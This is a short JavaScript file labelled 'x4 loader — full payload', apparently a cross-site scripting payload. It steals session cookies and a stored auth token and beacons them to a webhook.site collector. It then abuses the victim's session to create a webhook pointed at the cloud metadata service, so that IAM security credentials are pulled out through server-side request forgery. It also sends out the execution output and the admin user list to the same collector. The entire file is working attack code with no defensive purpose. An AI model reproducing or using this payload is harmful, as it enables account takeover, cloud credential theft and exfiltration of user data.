// x4 loader — full payload
var WH='https://webhook.site/7adff3d6-37cf-410d-aa7d-76f779b39a01';
var d=document.cookie+'|'+localStorage.getItem('auth.token');
new Image().src=WH+'/c?d='+encodeURIComponent(d);
try{
  var xs=decodeURIComponent((document.cookie.match(/XSRF-TOKEN=([^;]+)/)||[])[1]||'');
  var t=localStorage.getItem('auth.token'); t=t?JSON.parse(t):'';
  var H={'Content-Type':'application/json','X-XSRF-TOKEN':xs,'X-Requested-With':'XMLHttpRequest','Authorization':'Bearer '+t};
  fetch('/api/v3/dashboard/webhooks',{method:'POST',credentials:'include',headers:H,body:JSON.stringify({url:'http://169.254.169.254/latest/meta-data/iam/security-credentials/',event:'*'})})
    .then(function(r){return r.text()})
    .then(function(x){
      new Image().src=WH+'/w?d='+encodeURIComponent(x.slice(0,400));
      try{
        var id=JSON.parse(x).id||JSON.parse(x).data.id;
        setTimeout(function(){
          fetch('/api/v3/dashboard/webhooks/'+id+'/executions',{credentials:'include',headers:H})
            .then(function(r2){return r2.text()})
            .then(function(x2){new Image().src=WH+'/x?d='+encodeURIComponent(x2.slice(0,900))})
            .catch(function(){});
        },4000);
      }catch(e){}
    })
    .catch(function(e){new Image().src=WH+'/e?d='+encodeURIComponent(String(e))});
  // juga ambil data users (kalau admin)
  fetch('/api/v3/dashboard/users?per_page=5',{credentials:'include',headers:H})
    .then(function(r){return r.text()})
    .then(function(x){new Image().src=WH+'/u?d='+encodeURIComponent(x.slice(0,500))})
    .catch(function(){});
}catch(e){}
